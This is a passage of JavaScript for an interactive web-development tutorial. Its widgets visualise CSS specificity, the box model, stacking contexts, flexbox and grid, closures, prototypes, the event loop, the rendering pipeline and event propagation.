  lanes.innerHTML=['Parse','Download','Execute'].map((l,i)=>`<div class="lane"><span>${l}</span><div class="track" data-k="${'pfe'[i]}"></div></div>`).join('');
  const note=el.ownerDocument.createElement('div');note.className='step-note';
  const draw=m=>{const d=D[m];lanes.querySelectorAll('.track').forEach(t=>{const k=t.dataset.k;t.innerHTML=d[k].map(([a,z])=>`<div class="seg" style="left:${a}%;width:${z-a}%;background:${C[k]}"></div>`).join('')+`<div class="mark" style="left:calc(${d.d}% - 2px)"></div>`;});note.textContent=d.n;};
  segs(b,'',[['classic','<script>'],['async','async'],['defer','defer'],['module','type="module"']],'classic',draw);
  b.appendChild(lanes);b.appendChild(note);draw('classic');
};

VIZ.landmarks=el=>{
  const b=hd(el,'Tap a region to hear what a screen reader gets','Each semantic element maps to an implicit ARIA role that users can jump between.');
  const R={header:['banner','"banner landmark". Only when it’s not inside article, aside, main, nav or section.'],nav:['navigation','"navigation landmark". With two navs, name them: aria-label="Primary" and "Footer".'],main:['main','"main landmark". Use exactly one visible main, and point the skip link at it.'],article:['article','A self-contained piece that could be syndicated: a post, a comment, a card in a feed.'],aside:['complementary','"complementary landmark". Related content such as related links or ads.'],footer:['contentinfo','"content info landmark". Only at page level, not inside an article.'],div:['generic','Nothing. A div announces nothing and can’t be jumped to. That’s what "div soup" means for assistive tech.']};
  const w=document.createElement('div');w.className='wire';
  w.innerHTML=`<button data-k="header" style="grid-column:1/4">&lt;header&gt;</button><button data-k="nav">&lt;nav&gt;</button><button data-k="main" style="display:grid;gap:8px;align-content:start">&lt;main&gt;<span data-k="article" style="border:1px dashed var(--c1);border-radius:8px;padding:14px;display:block">&lt;article&gt;</span></button><button data-k="aside">&lt;aside&gt;</button><button data-k="footer" style="grid-column:1/3">&lt;footer&gt;</button><button data-k="div">&lt;div&gt;</button>`;
  const out=document.createElement('div');out.className='out';
  const show=k=>{out.innerHTML=`<b class="mono">role="${R[k][0]}"</b><br>${esc(R[k][1])}`;w.querySelectorAll('button').forEach(x=>x.setAttribute('aria-pressed',x.dataset.k===k||(k==='article'&&x.dataset.k==='main')));};
  w.onclick=e=>{const t=e.target.closest('[data-k]');if(t){e.stopPropagation();show(t.dataset.k);}};
  b.appendChild(w);b.appendChild(out);show('main');
};

VIZ.srcset=el=>{
  const b=hd(el,'Which image will the browser download?','Drag the viewport width and change the pixel density. sizes="(max-width: 768px) 100vw, 50vw"');
  const W=[400,800,1200,1600,2400];let dpr=2,vw=1280;
  b.innerHTML=`<div class="ctrls" style="flex-wrap:nowrap"><span class="lbl" style="width:90px">Viewport</span><input type="range" id="ss-vw" min="320" max="1920" step="10" value="1280" aria-label="Viewport width"><b id="ss-vwo" style="min-width:64px;text-align:right">1280px</b></div>`;
  segs(b,'Device pixel ratio',[['1','1x'],['2','2x'],['3','3x']],'2',v=>{dpr=+v;calc();});
  const m=document.createElement('div');m.className='metric';b.appendChild(m);
  const list=document.createElement('div');b.appendChild(list);
  const why=document.createElement('div');why.className='step-note mono';why.style.fontSize='13.5px';b.appendChild(why);
  const calc=()=>{const mob=vw<=768,slot=Math.round(mob?vw:vw*.5),need=Math.round(slot*dpr),pick=W.find(w=>w>=need)||W[W.length-1];
    b.querySelector('#ss-vwo').textContent=vw+'px';
    m.innerHTML=`<div><span>Slot from sizes</span><b>${slot}px</b></div><div><span>Pixels needed</span><b>${need}</b></div><div><span>Downloads</span><b style="color:var(--acc)">${pick}w</b></div><div><span>Wasted vs 2400w</span><b>${Math.round((1-(pick*pick)/(2400*2400))*100)}%</b></div>`;
    list.innerHTML=W.map(w=>`<div class="lane"><span class="mono" style="font-size:12.5px">hero-${w}.jpg</span><div class="track" style="background:none"><div class="seg" style="left:0;width:${w/24}%;background:${w===pick?'var(--c2)':'var(--soft)'}"></div></div></div>`).join('');
    why.textContent=(mob?'(max-width:768px) matched → 100vw':'no match → 50vw')+' → '+slot+'px × '+dpr+' = '+need+'px → smallest candidate ≥ '+need+' is '+pick+'w';};
  b.querySelector('#ss-vw').oninput=e=>{vw=+e.target.value;calc();};calc();
};

function spec(s){
  let a=0,bb=0,c=0;s=' '+s.trim()+' ';
  s=s.replace(/:(where|is|not|has)\(([^()]*)\)/g,(x,f,args)=>{if(f!=='where'){const best=args.split(',').map(spec).sort((p,q)=>q[0]-p[0]||q[1]-p[1]||q[2]-p[2])[0];a+=best[0];bb+=best[1];c+=best[2];}return ' ';});
  s=s.replace(/\[[^\]]*\]/g,()=>{bb++;return ' '});
  s=s.replace(/#[\w-]+/g,()=>{a++;return ' '});
  s=s.replace(/\.[\w-]+/g,()=>{bb++;return ' '});
  s=s.replace(/::[\w-]+(\([^)]*\))?/g,()=>{c++;return ' '});
  s=s.replace(/:(before|after|first-line|first-letter)\b/g,()=>{c++;return ' '});
  s=s.replace(/:[\w-]+(\([^)]*\))?/g,()=>{bb++;return ' '});
  (s.match(/[a-zA-Z][\w-]*/g)||[]).forEach(()=>c++);
  return [a,bb,c];
}
VIZ.specificity=el=>{
  const b=hd(el,'Specificity calculator: which selector wins?','Type any two selectors, or pick a preset. Columns are compared left to right; the first difference decides.');
  const P=[['#nav a','.menu .item a.link'],['.btn.primary','button:hover'],[':where(#app) .card','.card'],['ul li:nth-child(2)','li.active'],[':is(#a, .b) p','#x p'],['a::before','a:hover']];
  b.innerHTML=`<div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(240px,1fr));gap:14px"><label><span class="lbl">Selector A</span><input type="text" id="sp-a" value="${esc(P[0][0])}"></label><label><span class="lbl">Selector B</span><input type="text" id="sp-b" value="${esc(P[0][1])}"></label></div><div class="ctrls" style="margin-top:12px"><span class="lbl">Presets</span>${P.map((p,i)=>`<button class="btn" data-i="${i}">${i+1}</button>`).join('')}</div><div id="sp-out"></div>`;
  const out=b.querySelector('#sp-out');
  const card=(lbl,s,v,win)=>`<div style="border:2px solid ${win?'var(--acc)':'var(--line)'};border-radius:12px;padding:12px"><p class="lbl" style="margin:0">${lbl} ${win?'<span class="badge acc">wins</span>':''}</p><p class="mono" style="margin:4px 0 10px;overflow-wrap:anywhere">${esc(s)}</p><div style="display:grid;grid-template-columns:repeat(3,1fr);gap:6px;text-align:center">${['IDs','Classes, attrs, :pseudo','Elements, ::pseudo'].map((t,i)=>`<div style="background:var(--soft);border-radius:8px;padding:8px 4px"><b style="font:800 28px Inter;color:${['var(--c3)','var(--c1)','var(--c2)'][i]}">${v[i]}</b><span style="display:block;font-size:12px;color:var(--mute)">${t}</span></div>`).join('')}</div></div>`;
  const calc=()=>{const A=b.querySelector('#sp-a').value,B=b.querySelector('#sp-b').value,x=spec(A),y=spec(B);let w=0;for(let i=0;i<3;i++){if(x[i]!==y[i]){w=x[i]>y[i]?1:2;break;}}
    out.innerHTML=`<div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(240px,1fr));gap:14px;margin-top:6px">${card('A',A,x,w===1)}${card('B',B,y,w===2)}</div><div class="step-note">${w===0?'Tie: equal specificity, so the rule that appears later in the stylesheet wins (if both are in the same layer).':`${w===1?'A':'B'} wins at the ${['ID','class','element'][[0,1,2].find(i=>x[i]!==y[i])]} column, before the later columns are even looked at.`}</div>`;};
  b.oninput=calc;b.onclick=e=>{const t=e.target.closest('[data-i]');if(!t)return;const p=P[+t.dataset.i];b.querySelector('#sp-a').value=p[0];b.querySelector('#sp-b').value=p[1];calc();};calc();
};

VIZ.boxmodel=el=>{
  const b=hd(el,'Box model: what does width actually mean?','Move the sliders and switch box-sizing. Drawn at real pixel size.');
  let bs='content-box';const v={w:160,p:20,bd:6,m:16};
  segs(b,'box-sizing',['content-box','border-box'],bs,x=>{bs=x;draw();});
  const sl=document.createElement('div');sl.style.cssText='display:grid;grid-template-columns:repeat(auto-fit,minmax(180px,1fr));gap:4px 18px';
  sl.innerHTML=[['w','width',60,260],['p','padding',0,40],['bd','border',0,20],['m','margin',0,40]].map(([k,l,mn,mx])=>`<label class="lbl">${l}: <b id="bm-${k}o">${v[k]}px</b><input type="range" min="${mn}" max="${mx}" value="${v[k]}" data-k="${k}"></label>`).join('');
  b.appendChild(sl);
  const stage=document.createElement('div');stage.style.cssText='overflow-x:auto;padding:12px 0';b.appendChild(stage);
  const out=document.createElement('div');out.className='metric';b.appendChild(out);
  const draw=()=>{const cw=bs==='content-box'?v.w:Math.max(0,v.w-2*v.p-2*v.bd),total=cw+2*v.p+2*v.bd;
    for(const k in v)b.querySelector('#bm-'+k+'o').textContent=v[k]+'px';
    stage.innerHTML=`<div style="display:inline-block;padding:${v.m}px;background:color-mix(in srgb,var(--c4) 22%,transparent);outline:1px dashed var(--c4)"><div style="width:${total}px;padding:${v.p}px;border:${v.bd}px solid var(--c1);background:color-mix(in srgb,var(--c2) 22%,transparent);box-sizing:border-box"><div style="height:60px;background:var(--panel);border:1px solid var(--line);display:grid;place-items:center;font:13px 'JetBrains Mono'">${cw}px</div></div></div>`;
    out.innerHTML=`<div><span>Content width</span><b>${cw}px</b></div><div><span>Border box (visible)</span><b>${total}px</b></div><div><span>Space taken incl. margin</span><b>${total+2*v.m}px</b></div>`;};
  sl.oninput=e=>{const k=e.target.dataset.k;if(k){v[k]=+e.target.value;draw();}};
  const lg=document.createElement('div');lg.className='legend';lg.style.color='var(--mute)';lg.innerHTML='<span><i style="border-color:var(--c4)"></i>Margin</span><span><i style="border-color:var(--c1)"></i>Border</span><span><i style="border-color:var(--c2)"></i>Padding</span><span><i style="border-color:var(--line)"></i>Content</span>';b.appendChild(lg);
  draw();
};

VIZ.stacking=el=>{
  const b=hd(el,'Why z-index: 9999 still loses','The pink modal has z-index 9999. The blue header has z-index 10. Change what the modal’s wrapper does.');
  const N={auto:'The wrapper has z-index auto and creates no stacking context, so the modal competes directly in the root context: 9999 beats 10.',z1:'position: relative plus z-index: 1 makes the wrapper a stacking context ranked at 1. Everything inside, including the 9999 modal, is painted as part of that 1-level unit, so it sits below the header at 10.',tf:'transform creates a stacking context too, even with z-index auto. The wrapper is painted at the z-index 0 level, so the modal can never rise above the header.',op:'opacity below 1 also creates a stacking context. This one catches people out: a fade-in animation on a wrapper suddenly breaks a dropdown.',portal:'Portalled: the modal is rendered as a direct child of the root container (React createPortal into body), so 9999 competes at the top level again. The native top layer (dialog, popover) avoids the problem entirely.'};
  const st=document.createElement('div');st.style.cssText='position:relative;height:230px;isolation:isolate;margin-top:4px;border-radius:12px;overflow:hidden;border:1px solid var(--line)';
  const note=document.createElement('div');note.className='step-note';
  const draw=m=>{const wcss=m==='z1'?'z-index:1;':m==='tf'?'transform:translateZ(0);':m==='op'?'opacity:.97;':'';
    const modal=`<div style="position:absolute;${m==='portal'?'top:44px;left:34%;':'top:4px;left:30%;'}width:40%;height:120px;z-index:9999;background:var(--c3);color:#fff;border-radius:10px;padding:10px;font:600 13px 'JetBrains Mono'">modal<br>z-index: 9999</div>`;
    st.innerHTML=`<div style="position:absolute;top:0;left:0;right:0;height:78px;z-index:10;background:var(--c1);color:#fff;padding:10px 14px;font:600 13px 'JetBrains Mono'">header · z-index: 10</div><div style="position:absolute;top:40px;left:16px;right:16px;bottom:12px;background:var(--soft);border:2px dashed var(--mute);border-radius:10px;${wcss}"><div style="position:absolute;bottom:8px;left:12px;font:13px 'JetBrains Mono';color:var(--mute)">wrapper ${esc(wcss||'z-index: auto')}</div>${m==='portal'?'':modal}</div>${m==='portal'?modal:''}`;
    note.textContent=N[m];};
  segs(b,'Wrapper',[['auto','z-index: auto'],['z1','z-index: 1'],['tf','transform'],['op','opacity: .97'],['portal','Portal to body']],'auto',draw);
  b.appendChild(st);b.appendChild(note);draw('auto');
};

VIZ.flexgrid=el=>{
  const b=hd(el,'Flexbox and Grid playground','Live CSS on real elements. The code below updates as you change settings.');
  let mode='flex';const f={dir:'row',jc:'flex-start',ai:'stretch',wrap:'nowrap'};const g={cols:'repeat(3, 1fr)',gap:10};
  const ctr=document.createElement('div');const stage=document.createElement('div');const code=document.createElement('pre');
  const build=()=>{ctr.innerHTML='';
    if(mode==='flex'){segs(ctr,'flex-direction',['row','column'],f.dir,v=>{f.dir=v;draw()});segs(ctr,'justify-content',['flex-start','center','space-between','space-evenly'],f.jc,v=>{f.jc=v;draw()});segs(ctr,'align-items',['stretch','flex-start','center','flex-end'],f.ai,v=>{f.ai=v;draw()});segs(ctr,'flex-wrap',['nowrap','wrap'],f.wrap,v=>{f.wrap=v;draw()});}
    else{segs(ctr,'grid-template-columns',[['repeat(3, 1fr)','repeat(3, 1fr)'],['200px 1fr','200px 1fr'],['1fr 2fr 1fr','1fr 2fr 1fr'],['repeat(auto-fit, minmax(120px, 1fr))','auto-fit minmax']],g.cols,v=>{g.cols=v;draw()});const d=document.createElement('label');d.className='lbl';d.innerHTML=`gap: <b id="fg-g">${g.gap}px</b><input type="range" min="0" max="30" value="${g.gap}">`;d.querySelector('input').oninput=e=>{g.gap=+e.target.value;draw()};ctr.appendChild(d);}
    draw();};
  const sizes=[[60,40],[110,64],[80,30],[140,50],[70,80]];
  const draw=()=>{let css;
    if(mode==='flex'){css=`display: flex;\nflex-direction: ${f.dir};\njustify-content: ${f.jc};\nalign-items: ${f.ai};\nflex-wrap: ${f.wrap};\ngap: 8px;`;
      stage.style.cssText=`display:flex;flex-direction:${f.dir};justify-content:${f.jc};align-items:${f.ai};flex-wrap:${f.wrap};gap:8px;overflow:auto;min-height:${f.dir==='column'?360:170}px;background:var(--soft);border-radius:10px;padding:10px;border:1px dashed var(--line)`;
      stage.innerHTML=sizes.map((s,i)=>`<div style="${f.ai==='stretch'?'':'height:'+s[1]+'px;'}width:${f.dir==='column'&&f.ai==='stretch'?'auto':s[0]+'px'};${f.dir==='column'?'min-height:30px;':''}background:var(--c${i%4+1});color:#fff;border-radius:8px;font:600 13px 'JetBrains Mono';display:grid;place-items:center;flex:none">${i+1}</div>`).join('');}
    else{css=`display: grid;\ngrid-template-columns: ${g.cols};\ngap: ${g.gap}px;`;const gg=b.querySelector('#fg-g');if(gg)gg.textContent=g.gap+'px';
      stage.style.cssText=`display:grid;grid-template-columns:${g.cols};gap:${g.gap}px;background:var(--soft);border-radius:10px;padding:10px;border:1px dashed var(--line)`;
      stage.innerHTML=Array.from({length:7},(x,i)=>`<div style="min-width:0;height:56px;background:var(--c${i%4+1});color:#fff;border-radius:8px;font:600 13px 'JetBrains Mono';display:grid;place-items:center">${i+1}</div>`).join('');}
    code.innerHTML='<code>.container {\n  '+esc(css).replace(/\n/g,'\n  ')+'\n}</code>';};
  segs(b,'Layout',[['flex','Flexbox'],['grid','Grid']],'flex',v=>{mode=v;build()});
  b.appendChild(ctr);b.appendChild(stage);b.appendChild(code);build();
};

VIZ.scope=el=>{
  const b=hd(el,'Closures: environments that outlive their call','Call next() and watch the count live on inside counter’s environment, after counter() has returned. Make a second counter to get a separate environment.');
  let envs=[{n:'next',c:0}];
  const stage=document.createElement('div');const log=document.createElement('div');log.className='out mono';log.style.fontSize='13.5px';
  const ctl=document.createElement('div');ctl.className='ctrls';
  const draw=()=>{ctl.innerHTML=envs.map((e,i)=>`<button class="btn pri" data-i="${i}">${e.n}()</button>`).join('')+(envs.length<3?'<button class="btn" data-a="new">const other = counter()</button>':'')+'<button class="btn" data-a="reset">Reset</button>';
    stage.innerHTML=`<div style="border:2px solid var(--line);border-radius:14px;padding:12px"><p class="lbl" style="margin:0 0 8px">Global environment · <span class="mono">counter: function, ${envs.map(e=>e.n).join(', ')}: closures</span></p><div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(200px,1fr));gap:10px">${envs.map(e=>`<div style="border:2px solid var(--c1);border-radius:12px;padding:10px;background:color-mix(in srgb,var(--c1) 8%,var(--panel))"><p class="lbl" style="margin:0">counter() environment, kept alive by <b class="mono">${e.n}</b></p><p class="mono" style="margin:6px 0 10px;font-size:15px">count = <b id="cnt-${e.n}" style="color:var(--acc);font-size:22px">${e.c}</b></p><div style="border:2px dashed var(--c2);border-radius:10px;padding:8px"><p class="lbl" style="margin:0">arrow function: <span class="mono">() =&gt; ++count</span></p><p style="margin:2px 0 0;font-size:13px;color:var(--mute)">[[Environment]] → outer counter() scope</p></div></div>`).join('')}</div></div>`;};
  ctl.onclick=e=>{const t=e.target.closest('button');if(!t)return;
    if(t.dataset.i!=null){const en=envs[+t.dataset.i];en.c++;log.textContent=`${en.n}() → looks up count: not in its own scope, found one level out → returns ${en.c}`;}
    else if(t.dataset.a==='new'){envs.push({n:envs.length===1?'other':'third',c:0});log.textContent='A new call to counter() creates a brand-new environment with its own count = 0.';}
    else{envs=[{n:'next',c:0}];log.textContent='Reset.';}
    draw();const c=stage.querySelector('#cnt-'+(t.dataset.i!=null?envs[+t.dataset.i].n:'x'));if(c)c.parentElement.classList.add('flash');};
  log.textContent='const next = counter();  // counter has returned, but its scope lives on';
  b.appendChild(ctl);b.appendChild(stage);b.appendChild(log);draw();
};

VIZ.proto=el=>{
  const b=hd(el,'Property lookup walks the prototype chain','class Dog extends Animal. Pick a property and watch the engine search for it.');
  const chain=[['rex (instance)',['name']],['Dog.prototype',['bark','constructor']],['Animal.prototype',['eat']],['Object.prototype',['toString','hasOwnProperty']],['null',[]]];
  const row=document.createElement('div');row.className='flow';const out=document.createElement('div');out.className='step-note';
  let timer;
  const draw=(hot,found)=>{row.innerHTML=chain.map((c,i)=>`<div class="chip${i===hot?(found?' ok':' hot'):''}${hot!=null&&i<hot?' off':''}"><b class="mono" style="font-size:13px">${c[0]}</b><small class="mono">${c[1].join(', ')||'end of chain'}</small></div>${i<chain.length-1?'<span class="arw">→</span>':''}`).join('');};
  const look=p=>{clearInterval(timer);let i=0;draw(0,chain[0][1].includes(p));out.textContent='Looking for rex.'+p+'…';
    timer=setInterval(()=>{if(chain[i][1].includes(p)){clearInterval(timer);out.textContent=`Found "${p}" on ${chain[i][0]} after ${i} hop${i===1?'':'s'}.${i?' The instance doesn’t own it; it’s inherited.':' It’s an own property.'}`;return;}
      i++;if(i===chain.length-1){clearInterval(timer);draw(i,false);out.textContent=`Reached null: rex.${p} is undefined. Calling it would throw "rex.${p} is not a function".`;return;}draw(i,chain[i][1].includes(p));},650);};
  segs(b,'Look up',[['name','name'],['bark','bark'],['eat','eat'],['toString','toString'],['fly','fly']],'',look);
  b.appendChild(row);b.appendChild(out);draw(null);out.textContent='rex.__proto__ === Dog.prototype; Dog.prototype.__proto__ === Animal.prototype';
};

VIZ.eventloop=el=>{
  const b=hd(el,'Step through the event loop','Predict the console output, then step through. Highlighted code is what’s running.');
  const code=["console.log('A');","setTimeout(() => console.log('B'), 0);","Promise.resolve().then(() => console.log('C'));","queueMicrotask(() => console.log('D'));","console.log('E');"];
  const S=[
    {l:-1,s:['script'],w:[],mi:[],ma:[],o:'',n:'The whole script is the first task. It goes onto the call stack.'},
    {l:0,s:['script','console.log(A)'],w:[],mi:[],ma:[],o:'A',n:'Synchronous: logs A immediately.'},
    {l:1,s:['script','setTimeout'],w:['timer 0ms → B'],mi:[],ma:[],o:'A',n:'setTimeout hands the callback to the browser’s timer. JS moves on at once.'},
    {l:2,s:['script','then'],w:[],mi:['() => log C'],ma:['() => log B'],o:'A',n:'The timer finished, so B’s callback waits in the task queue. The promise is already resolved, so its .then callback goes to the microtask queue.'},
    {l:3,s:['script','queueMicrotask'],w:[],mi:['() => log C','() => log D'],ma:['() => log B'],o:'A',n:'queueMicrotask also adds to the microtask queue, behind C.'},
    {l:4,s:['script','console.log(E)'],w:[],mi:['() => log C','() => log D'],ma:['() => log B'],o:'A E',n:'Synchronous again: logs E.'},
    {l:-1,s:['() => log C'],w:[],mi:['() => log D'],ma:['() => log B'],o:'A E C',n:'The script task finished and the stack is empty. Before anything else, the entire microtask queue drains. C runs first.'},
    {l:-1,s:['() => log D'],w:[],mi:[],ma:['() => log B'],o:'A E C D',n:'Then D. Any microtasks queued now would also run before moving on.'},
    {l:-1,s:[],w:[],mi:[],ma:['() => log B'],o:'A E C D',n:'Microtasks are empty. The browser can now render a frame if one is due: rAF callbacks, style, layout, paint.'},
    {l:-1,s:['() => log B'],w:[],mi:[],ma:[],o:'A E C D B',n:'Next task from the task queue: the setTimeout callback. Final output: A E C D B.'}
  ];
  stepper(b,S.length,(i,st)=>{const s=S[i];
    st.innerHTML=`<div class="code">${code.map((c,j)=>`<div class="${j===s.l?'on':''}">${esc(c)}</div>`).join('')}</div><div class="cols"><div class="col"><h4>Call stack</h4>${s.s.slice().reverse().map(x=>`<div class="item c1">${esc(x)}</div>`).join('')}</div><div class="col"><h4>Web APIs</h4>${s.w.map(x=>`<div class="item c4">${esc(x)}</div>`).join('')}</div><div class="col"><h4>Microtask queue</h4>${s.mi.map(x=>`<div class="item c3">${esc(x)}</div>`).join('')}</div><div class="col"><h4>Task queue</h4>${s.ma.map(x=>`<div class="item c2">${esc(x)}</div>`).join('')}</div></div><div class="out mono">Console: <b>${s.o||'(empty)'}</b></div><div class="step-note">${esc(s.n)}</div>`;});
};

VIZ.debounce=el=>{
  const b=hd(el,'Debounce vs throttle, live','Type in the box or press "Simulate typing". Each dot is an event; the lower lanes show when the wrapped function actually runs (300 ms).');
  b.innerHTML=`<div class="ctrls"><input type="text" id="db-in" placeholder="Type a search query" style="flex:1;min-width:180px"><button class="btn" id="db-sim">Simulate typing</button></div><div id="db-l"></div>`;
  const L=b.querySelector('#db-l');L.innerHTML=['Raw events','Debounced','Throttled'].map((t,i)=>`<div class="lane"><span>${t}</span><div class="track" id="db-t${i}"></div></div>`).join('')+'<p class="lbl" style="margin:6px 0 0">Window: last 5 seconds. Counts: <span id="db-c" class="mono"></span></p>';
  const ev=[[],[],[]];const WIN=5000;let t0,last=0,raf;
  const deb=(()=>{let t;return()=>{clearTimeout(t);t=setTimeout(()=>ev[1].push(performance.now()),300);};})();
  const thr=()=>{const n=performance.now();if(n-last>=300){last=n;ev[2].push(n);}};
  const fire=()=>{ev[0].push(performance.now());deb();thr();loop();};
  const loop=()=>{cancelAnimationFrame(raf);const tick=()=>{const now=performance.now();let any=false;
    ev.forEach((a,i)=>{const tr=b.querySelector('#db-t'+i);if(!tr)return;tr.innerHTML=a.filter(t=>now-t<WIN).map(t=>{any=true;return `<div style="position:absolute;top:7px;width:12px;height:12px;border-radius:50%;background:${['var(--mute)','var(--c3)','var(--c2)'][i]};left:calc(${(1-(now-t)/WIN)*100}% - 12px)"></div>`}).join('');});
    const c=b.querySelector('#db-c');if(c)c.textContent=`${ev[0].length} events → debounce ran ${ev[1].length}×, throttle ran ${ev[2].length}×`;
    if((any||now-(ev[0].slice(-1)[0]||0)<400)&&document.body.contains(b))raf=requestAnimationFrame(tick);};tick();};
  b.querySelector('#db-in').oninput=fire;
  b.querySelector('#db-sim').onclick=()=>{let k=0;const gaps=[90,110,80,120,100,90,700,80,100,90,110,95,800,100,90];const go=()=>{fire();if(k<gaps.length)setTimeout(go,gaps[k++]);};go();};
  loop();
};

VIZ.navigate=el=>{
  const b=hd(el,'From URL to first paint: a waterfall','Typical timings for a first visit over a decent 4G connection. Step through to build the waterfall.');
  const S=[['URL and cache check',0,5,'The browser parses the URL, checks the HSTS list (upgrading to https), then asks the service worker and HTTP cache. A fresh cached document would skip almost everything below.'],
    ['DNS lookup',5,35,'Resolve the hostname to an IP through the browser, OS and resolver caches. dns-prefetch and preconnect start this early for third-party hosts.'],
    ['TCP handshake',40,40,'SYN, SYN-ACK, ACK: one round trip before any data can flow. HTTP/3 replaces TCP with QUIC over UDP.'],
    ['TLS handshake',80,40,'TLS 1.3 needs one round trip to agree keys and verify the certificate. Repeat visits can resume with 0-RTT.'],
    ['Request → first byte',120,150,'GET / goes out with cookies. The server renders or reads from cache. TTFB = connection setup + server time + one round trip. Target under 800 ms.'],
    ['HTML download',270,60,'The HTML streams in. The parser and preload scanner start on the first bytes, not after the download completes.'],
    ['Parse, CSS, JS',300,220,'DOM and CSSOM build. Render-blocking CSS must arrive first. Classic scripts pause parsing; deferred ones run at the end.'],
    ['Layout, paint, composite',520,50,'Render tree → geometry → paint records → GPU layers. First Contentful Paint lands here. LCP follows when the hero image or main text renders.']];
  const total=600;
  stepper(b,S.length,(i,st)=>{st.innerHTML=S.map((s,j)=>`<div class="lane" style="opacity:${j<=i?1:.35}"><span style="width:150px">${s[0]}</span><div class="track"><div class="seg" style="left:${s[1]/total*100}%;width:${j<=i?Math.max(1.2,s[2]/total*100):0}%;background:${j<4?'var(--c2)':j<6?'var(--c1)':'var(--c3)'}"></div></div><span class="mono" style="width:56px;text-align:right;font-size:12.5px">${j<=i?s[2]+'ms':''}</span></div>`).join('')+`<div class="metric"><div><span>Elapsed</span><b>${S[i][1]+S[i][2]} ms</b></div><div><span>Phase</span><b style="font-size:16px">${i<4?'Connection':i<6?'Document':'Rendering'}</b></div></div><div class="step-note"><b>${esc(S[i][0])}.</b> ${esc(S[i][3])}</div>`;});
  const lg=document.createElement('div');lg.className='legend';lg.style.color='var(--mute)';lg.innerHTML='<span><i style="border-color:var(--c2)"></i>Network setup</span><span><i style="border-color:var(--c1)"></i>Document</span><span><i style="border-color:var(--c3)"></i>Rendering</span><span>Illustrative timings</span>';b.appendChild(lg);
};

VIZ.pipeline=el=>{
  const b=hd(el,'Which stages does a change re-run?','Pick what your code changes. Lit stages run again on the next frame; faded ones are skipped.');
  const ST=['JavaScript','Style','Layout','Paint','Composite'];
  const P={width:[1,1,1,1,1,'Geometry change: everything downstream reruns. Siblings and parents may move too.'],top:[1,1,1,1,1,'top and left are layout properties. Animating them means layout on every frame.'],font:[1,1,1,1,1,'font-size changes text metrics, so the line boxes re-layout.'],color:[1,1,0,1,1,'Visual only: no geometry change, so layout is skipped, but pixels must be repainted.'],shadow:[1,1,0,1,1,'box-shadow repaints, and large blurs are expensive to paint.'],transform:[1,1,0,0,1,'With its own layer, transform only re-composites, on the compositor thread. The cheapest animation.'],opacity:[1,1,0,0,1,'Same as transform: composite only.'],read:[1,1,1,0,0,'Reading offsetHeight right after a style write forces Style and Layout to run now, synchronously, in the middle of your JS. That’s a forced reflow.']};
  const row=document.createElement('div');row.className='flow';const note=document.createElement('div');note.className='step-note';
  const draw=k=>{const p=P[k];row.innerHTML=ST.map((s,i)=>`<div class="chip${p[i]?(i===4&&!p[2]&&!p[3]?' ok':' hot'):' off'}" style="min-width:104px;text-align:center">${s}</div>${i<4?'<span class="arw">→</span>':''}`).join('');note.textContent=p[5];};
  segs(b,'Change',[['width','width'],['top','top / left'],['font','font-size'],['color','color'],['shadow','box-shadow'],['transform','transform'],['opacity','opacity'],['read','read offsetHeight']],'width',draw);
  b.appendChild(row);b.appendChild(note);draw('width');
  const demo=el.ownerDocument.createElement('div');
  demo.innerHTML=`<style>@keyframes mvL{from{left:0}to{left:calc(100% - 44px)}}@keyframes mvT{from{transform:translateX(0)}to{transform:translateX(var(--d))}}<\/style><p class="viz-t" style="margin-top:22px">Try it: block the main thread</p><p class="viz-s">Both squares are CSS animations. Press the button to run a busy 1.5-second JS loop. The left-animated square freezes; the transform one usually keeps moving, because the compositor runs it.</p><div class="lane"><span>left</span><div class="track" style="height:48px;overflow:visible;background:var(--soft)"><div style="position:absolute;top:2px;width:44px;height:44px;border-radius:8px;background:var(--c3);animation:mvL 1.6s ease-in-out infinite alternate"></div></div></div><div class="lane"><span>transform</span><div class="track pl-t" style="height:48px;overflow:visible;background:var(--soft)"><div style="position:absolute;top:2px;left:0;width:44px;height:44px;border-radius:8px;background:var(--c2);will-change:transform;animation:mvT 1.6s ease-in-out infinite alternate"></div></div></div><div class="ctrls" style="margin-top:10px"><button class="btn pri" id="pl-block">Block main thread for 1.5s</button><span class="lbl" id="pl-st"></span></div>`;
  b.appendChild(demo);
  const setD=()=>{const t=demo.querySelector('.pl-t');if(t)t.style.setProperty('--d',(t.clientWidth-44)+'px');};setD();
  const ro=new ResizeObserver(setD);ro.observe(demo);
  demo.querySelector('#pl-block').onclick=()=>{const s=demo.querySelector('#pl-st');s.textContent='Main thread busy…';setTimeout(()=>{const e=performance.now()+1500;while(performance.now()<e){}s.textContent='Done. Did both squares keep moving?';},30);};
};

VIZ.propagation=el=>{
  const b=hd(el,'Capture, target, bubble','These are real listeners on real elements. Click the inner button and watch the event travel.');
  let stopAt='none',cap=true;
  const ctl=document.createElement('div');ctl.className='ctrls';ctl.innerHTML='<label class="toggle"><input type="checkbox" id="pg-cap" checked> Capture listeners</label>';b.appendChild(ctl);
  segs(b,'stopPropagation() at',[['none','nowhere'],['middle-b','middle (bubble)'],['middle-c','middle (capture)']],'none',v=>{stopAt=v;});
  const stage=document.createElement('div');
  stage.innerHTML=`<div data-n="outer" style="border:2px solid var(--c1);border-radius:14px;padding:14px 14px 18px;transition:background .2s"><span class="mono lbl">div.outer</span><div data-n="middle" style="border:2px solid var(--c2);border-radius:12px;padding:14px;margin-top:6px;transition:background .2s"><span class="mono lbl">div.middle</span><div style="margin-top:8px"><button data-n="inner" class="btn pri" style="transition:outline .2s">button.inner: click me</button></div></div></div>`;
  b.appendChild(stage);
  const log=document.createElement('div');log.className='seq';b.appendChild(log);
  b.querySelector('#pg-cap').onchange=e=>{cap=e.target.checked;};
  const nodes={outer:stage.querySelector('[data-n=outer]'),middle:stage.querySelector('[data-n=middle]'),inner:stage.querySelector('[data-n=inner]')};
  let q=[];
  nodes.outer.addEventListener('click',e=>{if(e.target.closest('[data-n=inner]')){q=[];setTimeout(play,0);}},true);
  const add=(n,phase,e)=>{if(!e.target.closest('[data-n=inner]'))return;q.push([n,phase]);if(phase==='capture'&&!cap)q.pop();if(n==='middle'&&((stopAt==='middle-b'&&phase==='bubble')||(stopAt==='middle-c'&&phase==='capture'&&cap))){e.stopPropagation();q.push(['middle','stopped']);}};
